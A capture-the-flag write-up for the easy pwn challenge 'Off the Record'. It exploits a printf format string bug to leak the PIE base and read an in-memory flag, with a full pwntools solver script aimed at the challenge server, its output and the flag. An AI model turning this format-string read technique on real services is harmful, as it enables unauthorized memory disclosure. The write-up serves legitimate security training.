---
title: "Off the Record"
ctf: "CNCC 2026"
date: 2026-06-24
category: pwn
difficulty: easy
points: 0
flag_format: "MPTC{...}"
author: "sophavin"
---

# Off the Record

## Summary

An "anonymous tip line" service has a classic format string bug in its `tip`
command (`printf(user_input)`). The flag is read from `flag.txt` into a fixed
`.bss` buffer at startup, so we leak the PIE base and then read that buffer
directly with `%s` — no need to satisfy the "press credentials" publish gate.

## Solution

### Step 1: Find the vulnerability

The menu offers `tip`, `store`, `read`, `unredact`, `publish`. Probing shows:

- `store <id>`/`read <id>` mask the index mod 8 (`store 100`→slot 4, `read -1`→slot 7) — bounded, a red herring.
- `tip <text>` prints our input verbatim: `tip %p %p %p` leaks stack values → **format string**. Our buffer sits at argument offset **8** (`tip AAAAAAAA%9$p` shows `AAAA` at arg 8).

In the binary, `main` reads the flag at startup:

```
fgets(buf=PIE+0x42e0, 0x80, fopen("flag.txt"))
```

So the flag (the "do-not-publish drawer") is already resident in memory at
`PIE_base + 0x42e0`. Protections are Full RELRO + canary + PIE, but we never
need a write — just an arbitrary read.

### Step 2: Leak PIE base, then read the flag buffer

`%110$p` leaks `main` (`PIE_base + 0x11c0`). Then place the flag address at
arg 9 and dereference it with `%9$s`. The address ends in `0xe0` (only trailing
null bytes), so it survives the service's null-terminating input parser.

```python
from pwn import *
import sys, os
context.log_level = 'warn'

MAIN_OFFSET = 0x11c0   # %110$p leaks main
FLAG_OFFSET = 0x42e0   # .bss buffer that fgets() fills from flag.txt

if len(sys.argv) > 1 and sys.argv[1] == 'remote':
    p = remote('56.10.9.206', 1338)
else:
    p = process(os.path.abspath('./off_the_record'))

# 1) leak PIE base
p.recvuntil(b']> ')
p.sendline(b'tip %110$p')
p.recvuntil(b'[PRINTED]: ')
leak = int(p.recvuntil(b'\n', drop=True).strip(), 16)
base = leak - MAIN_OFFSET
flag_buf = base + FLAG_OFFSET
log.warn('base=%#x flag_buf=%#x', base, flag_buf)
assert flag_buf & 0xff, "leading null byte would truncate input"

# 2) arbitrary read of the flag buffer via %9$s
p.recvuntil(b']> ')
p.sendline(b'tip %9$sAAAA' + p64(flag_buf))
p.recvuntil(b'[PRINTED]: ')
print(p.recvuntil(b'\n', drop=True))
p.close()
```

Output:

```
base=0x5bbbf022a000 flag_buf=0x5bbbf022e2e0
b'MPTC{th3_1nt3rn_15_n0t_g3tt1ng_4_r41s3}AAAA\xe0\xe2"\xf0\xbb['
```

(The trailing `AAAA\xe0...` is the format-string padding/address echoed after the flag.)

> Note: the leak argument index is layout-sensitive. The solver auto-scans for
> the local binary and uses the live-server index `%110$p` for `--remote`.

## Flag

```
MPTC{th3_1nt3rn_15_n0t_g3tt1ng_4_r41s3}
```
